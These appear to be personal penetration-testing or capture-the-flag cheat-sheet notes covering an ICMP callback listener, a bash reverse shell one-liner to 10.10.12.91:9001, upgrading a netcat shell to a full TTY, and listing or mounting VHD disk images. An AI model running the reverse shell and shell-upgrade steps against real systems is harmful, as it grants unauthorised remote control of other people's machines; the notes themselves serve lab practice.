* Listen for ICMP / ping call backs by - `tcpdump -i tun0 icmp`
* Shells can be stripped down to remove reverse shell functionality, make sure you are in bash before executing reverse shell payload for bash! complete payload would be - `bash -c 'bash -i >& /dev/tcp/10.10.12.91/9001 0>&1'`
* upgrade nc shell to tty - 

`# In reverse shell`

`$ python -c 'import pty; pty.spawn("/bin/bash")'`

`Ctrl-Z`

`# In Kali`

 `stty raw -echo`

 `fg`

`# In reverse shell`
 
`export SHELL=bash`

`export TERM=xterm-256color`

`reset`

* `vhd` files ( Virtual Hard Disks ) can be viewed by - `7z l <name of vhd >`

* `vhd` files can be mounted through this command `guestmount --add <name of vhd> --inspector --ro -v <target directory ` ; Here `--ro` is used for read only.
